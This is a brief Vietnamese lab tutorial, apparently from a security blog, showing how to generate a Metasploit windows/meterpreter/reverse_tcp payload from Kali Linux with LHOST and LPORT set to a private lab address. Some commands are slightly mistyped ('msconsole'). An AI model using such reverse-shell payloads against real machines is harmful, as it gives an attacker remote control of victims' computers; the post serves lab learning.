---
title: "LAB C2 - Cách khởi tạo shell code tấn công"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "Khởi chạy shell trên kali-linux:"
draft: false
---Khởi chạy shell trên kali-linux:

Mở terminal quyền root:

- msfdb init
- msconsole

msf6 > use /payload/windows/meterpreter/reverse\_tcp

- set LHOST 10.0.2.4 (ip máy kali-linux)
- set LPORT 4445 (port trả về máy kali-linux)

![](/images/lab-c2-cach-khoi-tao-shell-code-tan-cong-image-43.png)

- show options (xem các cấu hình)
- có 2 lệnh dùng kiểm tra shell  “run” và “generate”
- ở đây ta dùng “generate” kết quả như hình dưới.

Như vậy chúng ta đã khai chạy được shell meta

![](/images/lab-c2-cach-khoi-tao-shell-code-tan-cong-image-44.png)
